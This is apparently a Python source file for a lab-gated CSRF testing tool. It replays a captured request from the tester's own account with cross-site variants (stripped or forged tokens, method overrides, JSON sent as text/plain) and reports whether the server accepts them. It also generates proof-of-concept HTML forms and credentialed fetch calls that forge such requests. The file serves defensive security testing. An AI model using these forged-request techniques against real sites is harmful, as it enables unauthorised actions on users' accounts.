"""[EXPLOIT: lab-only] csrf-prover — replays ONE captured state-changing
request of your OWN test account the way a foreign website could send it
(CWE-352).

Gate (core/lab_gate.py, before the first request): env LAB=1; a
non-loopback target also needs LAB_REMOTE_ACK=<written authorisation>.
Every replay repeats the captured action on that account, so
--confirm-state-change is required as well.

Niche vs existing code: form_csrf_checker only looks for a token field in
HTML; cookie_scope reads cookie flags. Neither shows whether the server
actually checks anything. This skill does.

Method:
  baseline : the captured request unchanged must work.
  control  : without the Cookie header it must fail. An endpoint that works
             without a session has no CSRF issue, so no claim is made.
  variants : foreign Origin, no Referer, no custom headers, only content
             types a browser sends without a preflight. No token, empty,
             random, another user's token (--other-token), GET instead of
             POST, _method override, JSON sent as text/plain or as a form.
  claim    : a variant that gets the same answer as the baseline, twice.

SameSite decides whether a browser would attach the cookie, and a script
cannot see that, so say what the session cookie uses (--samesite):
  none -> any accepted variant is proof (L3)
  lax  -> only an accepted top-level GET is proof
  unset / unknown -> reproduced (L2); confirm in a browser
  strict -> a lead: SameSite is the only thing protecting the endpoint

Exit: 0 report written; 2 refused / input error.
"""
from __future__ import annotations

import argparse
import html
import json
import re
import secrets
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "core"))
from findings import make_finding, write_findings  # noqa: E402
from http_probe import Probe, parse_raw_request, same_page  # noqa: E402
import lab_gate  # noqa: E402

TOOL = "csrf-prover"
SCHEMA = "secai.csrf-prover/1"
BUDGET = 16
TOKEN_RE = re.compile(r"csrf|xsrf|authenticity|requestverification|anti.?forgery|^_?token$|^nonce$", re.I)
FOREIGN = {"Origin": "https://foreign-site.example", "Sec-Fetch-Site": "cross-site"}
FORM = "application/x-www-form-urlencoded"


def _is_token(name: str, field: "str | None") -> bool:
    return name == field if field else bool(TOKEN_RE.search(name))


def _multipart(pairs: list) -> tuple[str, bytes]:
    b = "secai" + secrets.token_hex(8)
    body = "".join(f'--{b}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n' for k, v in pairs)
    return f"multipart/form-data; boundary={b}", (body + f"--{b}--\r\n").encode()


def build_variants(req: dict, field: "str | None" = None, other: "str | None" = None) -> tuple[list[dict], bool]:
    """-> (variants a browser can send cross-site, whether a token was found)."""
    parts = urllib.parse.urlsplit(req["url"])
    q = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
    ctype = next((v for k, v in req["headers"].items() if k.lower() == "content-type"), "").lower()
    text = req["body"].decode("utf-8", "replace")
    doc = None
    if "json" in ctype:
        try:
            doc = json.loads(text)
        except json.JSONDecodeError:
            doc = None
    pairs = urllib.parse.parse_qsl(text, keep_blank_values=True) if doc is None and "multipart" not in ctype else []
    names = [k for k, _ in q + pairs] + (list(doc) if isinstance(doc, dict) else []) + list(req["headers"])
    tokens = [n for n in names if _is_token(n, field)]
    q0 = [(k, v) for k, v in q if k not in tokens]
    p0 = [(k, v) for k, v in pairs if k not in tokens]
    d0 = {k: v for k, v in doc.items() if k not in tokens} if isinstance(doc, dict) else doc

    def url(query):
        return urllib.parse.urlunsplit(parts._replace(query=urllib.parse.urlencode(query)))
    enc = urllib.parse.urlencode
    out: list[dict] = []

    def add(name, method, u, ct=None, body=None, fields=None):
        out.append({"name": name, "method": method, "url": u, "ctype": ct, "body": body, "fields": fields or []})

    simple_post = req["method"] == "POST"
    if req["method"] == "GET":
        add("no-token", "GET", url(q0))
    elif doc is not None:
        raw = json.dumps(d0).encode()
        if simple_post:
            add("json-as-text-plain", "POST", url(q0), "text/plain", raw, [("json", raw.decode())])
            add("json-as-form", "POST", url(q0), FORM, raw, [("json", raw.decode())])
            if isinstance(d0, dict) and all(not isinstance(v, (dict, list)) for v in d0.values()):
                add("json-as-params", "POST", url(q0), FORM, enc(d0).encode(), list(d0.items()))
        else:
            add("method-override", "POST", url(q0 + [("_method", req["method"])]), "text/plain", raw,
                [("json", raw.decode())])
    elif simple_post:
        add("no-token", "POST", url(q0), FORM, enc(p0).encode(), p0)
        for name, value in (("empty-token", ""), ("random-token", secrets.token_hex(16)), ("other-token", other)):
            in_q = [k for k, _ in q if k in tokens]
            if tokens and value is not None:
                put = [(k, value) for k in tokens if k not in in_q and k not in req["headers"]]
                if put or in_q:
                    add(name, "POST", url(q0 + [(k, value) for k in in_q]), FORM, enc(p0 + put).encode(), p0 + put)
        ct, body = _multipart(p0)
        add("as-multipart", "POST", url(q0), ct, body, p0)
        add("method-get", "GET", url(q0 + p0))
        add("method-get-override", "GET", url(q0 + p0 + [("_method", "POST")]))
    else:
        add("method-override", "POST", url(q0), FORM, enc(p0 + [("_method", req["method"])]).encode(),
            p0 + [("_method", req["method"])])
    return out, bool(tokens)


def poc_html(v: dict) -> str:
    if v["method"] == "GET":
        return f'<a href="{html.escape(v["url"])}">open</a>'
    if v["ctype"] and (v["ctype"].startswith("text/plain") or v["name"] == "json-as-form"):
        return (f"<form><button type=button onclick=\"fetch('{html.escape(v['url'])}',{{method:'POST',"
                f"mode:'no-cors',credentials:'include',headers:{{'Content-Type':'{v['ctype']}'}},"
                f"body:document.getElementById('b').textContent}})\">send</button></form>"
                f"<pre id=b>{html.escape(v['body'].decode('utf-8', 'replace'))}</pre>")
    enc = ' enctype="multipart/form-data"' if (v["ctype"] or "").startswith("multipart") else ""
    rows = "".join(f'<input type="hidden" name="{html.escape(str(k))}" value="{html.escape(str(x))}">'
                   for k, x in v["fields"])
    return f'<form method="POST" action="{html.escape(v["url"])}"{enc}>{rows}<button>send</button></form>'


def _clear(url: str, title: str, why: str, compared: bool = True) -> dict:
    return make_finding(tool=TOOL, target_url=url, lab_only=True, title=title, severity="info", description=why,
                        evidence_kind="request-response", finding_class="posture",
                        status="confirmed" if compared else "unconfirmed",
                        verdict=0, confidence=1.0, extra={"category": "CLEAR" if compared else "MISC"})


def audit(url: str, samesite: str, obs: dict) -> tuple[list[dict], dict]:
    """Pure: {baseline_ok, control_ok, accepted: [variant + request/response], token_found} -> (rows, meta)."""
    acc = obs["accepted"]
    meta = {"url": url, "schema": SCHEMA, "samesite": samesite, "accepted": [v["name"] for v in acc],
            "token_found": obs["token_found"], "variants_tried": obs["tried"]}
    common = {"tool": TOOL, "target_url": url, "lab_only": True}
    if not obs["baseline_ok"]:
        return [_clear(url, f"No claim for {url}", "The baseline (the captured request unchanged) does not work, so "
                      "nothing can be compared. Capture a fresh request.", compared=False)], meta
    if obs["control_ok"]:
        return [_clear(url, f"No session needed on {url}", "The request also works without the session cookie: this is "
                      "a public action, not CSRF.")], meta
    if not acc:
        return [_clear(url, f"Cross-site replay rejected on {url}",
                      f"None of {obs['tried']} cross-site variants was accepted.")], meta
    usable = [v for v in acc if samesite == "none" or (samesite == "lax" and v["method"] == "GET")]
    best = (usable or acc)[0]
    level = 3 if usable else 1 if samesite == "strict" else 2 if samesite in ("unset", "unknown") else 1
    note = {
        "none": "The session cookie is SameSite=None, so a browser attaches it.",
        "lax": "The session cookie is SameSite=Lax: " + ("a top-level GET still carries it." if usable else
               "a browser does not attach it to these requests, so SameSite is the only protection left."),
        "strict": "The session cookie is SameSite=Strict, which is the only protection left.",
        "unset": "The cookie has no SameSite attribute; browsers differ here. Confirm in a browser.",
        "unknown": "SameSite of the session cookie was not given. Check it, then confirm in a browser."}[samesite]
    rows = [make_finding(
        **common, title=f"State change accepted from a foreign site on {url}",
        severity="medium" if level >= 2 else "low", cwe="CWE-352",
        description=f"The server accepted these cross-site variants twice, exactly like the original: "
                    f"{', '.join(meta['accepted'])}. The same request without the session was refused. {note}",
        recommendation="Bind an unpredictable token to the session and check it on every state change, "
                       "refuse GET and unexpected content types there, compare Origin with your own host, "
                       "and set SameSite on the session cookie.",
        request=best["request"], response=best["response"], poc=poc_html(best),
        evidence_kind="differential", status="confirmed", verdict=level,
        confidence=1.0 if level == 3 else 0.7,
        extra={"category": "PROVEN" if level == 3 else "LEAD", "safety_class": "state-changing",
               "accepted": meta["accepted"]})]
    return rows, meta


def main(argv: "list[str] | None" = None) -> int:
    ap = argparse.ArgumentParser(description="[EXPLOIT: lab-only] csrf-prover: cross-site replay of one "
                                             "captured request of your own account. Requires env LAB=1.")
    ap.add_argument("--request", required=True, help="file with the captured raw HTTP request")
    ap.add_argument("--scheme", choices=["https", "http"], default="https")
    ap.add_argument("--samesite", choices=["none", "lax", "strict", "unset", "unknown"], default="unknown",
                    help="SameSite value of the session cookie")
    ap.add_argument("--token-field", help="name of the CSRF field or header (default: detected)")
    ap.add_argument("--other-token", help="valid token from a second own account")
    ap.add_argument("--success-text", help="text that only a successful answer contains")
    ap.add_argument("--confirm-state-change", action="store_true",
                    help="required: every replay repeats the action on your account")
    ap.add_argument("--out", default="csrf_prover.json")
    args = ap.parse_args(argv)

    def bad(msg: str) -> int:
        print(f"[{TOOL}] input error: {msg}", file=sys.stderr)
        return 2
    try:
        req = parse_raw_request(Path(args.request).read_text(encoding="utf-8", errors="replace"), args.scheme)
    except (OSError, ValueError) as exc:
        return bad(str(exc))
    refused, gate = lab_gate.check(req["url"], TOOL)
    if refused is not None:
        return refused
    cookie = next((v for k, v in req["headers"].items() if k.lower() == "cookie"), "")
    if not cookie:
        return bad("the captured request has no Cookie header; CSRF needs a cookie session")
    if not args.confirm_state_change:
        return bad("add --confirm-state-change: every replay repeats the action on your account")
    probe = Probe(BUDGET, user_agent="secai-csrf-lab")
    body = req["body"] or None
    base = probe.send(req["url"], req["method"], req["headers"], body)

    def ok(r: dict) -> bool:
        if r["status"] is None or r["status"] >= 400:
            return False
        return args.success_text in r["body"] if args.success_text else same_page(r, base)
    obs = {"baseline_ok": base["status"] is not None and base["status"] < 400 and
           (not args.success_text or args.success_text in base["body"]),
           "control_ok": False, "accepted": [], "tried": 0, "token_found": False}
    if obs["baseline_ok"]:
        anon = {k: v for k, v in req["headers"].items() if k.lower() not in ("cookie", "authorization")}
        obs["control_ok"] = ok(probe.send(req["url"], req["method"], anon, body))
    if obs["baseline_ok"] and not obs["control_ok"]:
        todo, obs["token_found"] = build_variants(req, args.token_field, args.other_token)
        for v in todo:
            obs["tried"] += 1
            h = {"Cookie": cookie, **FOREIGN, **({"Content-Type": v["ctype"]} if v["ctype"] else {})}
            r = probe.send(v["url"], v["method"], h, v["body"])
            if ok(r) and probe.sent < BUDGET and ok(probe.send(v["url"], v["method"], h, v["body"])):
                obs["accepted"].append({**v, "request": r["request"],
                                        "response": f"HTTP {r['status']}\n{r['body'][:300]}"})
            if probe.sent >= BUDGET - 1:
                break
    rows, meta = audit(req["url"].partition("?")[0], args.samesite, obs)
    meta.update(gate)
    meta.update({"requests": probe.sent, "safety_class": "state-changing", "tier": "exploit-lab",
                 "lab_only": True})
    write_findings(args.out, rows, meta)
    print(f"{TOOL}: accepted={meta['accepted']} ({probe.sent} requests) -> {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
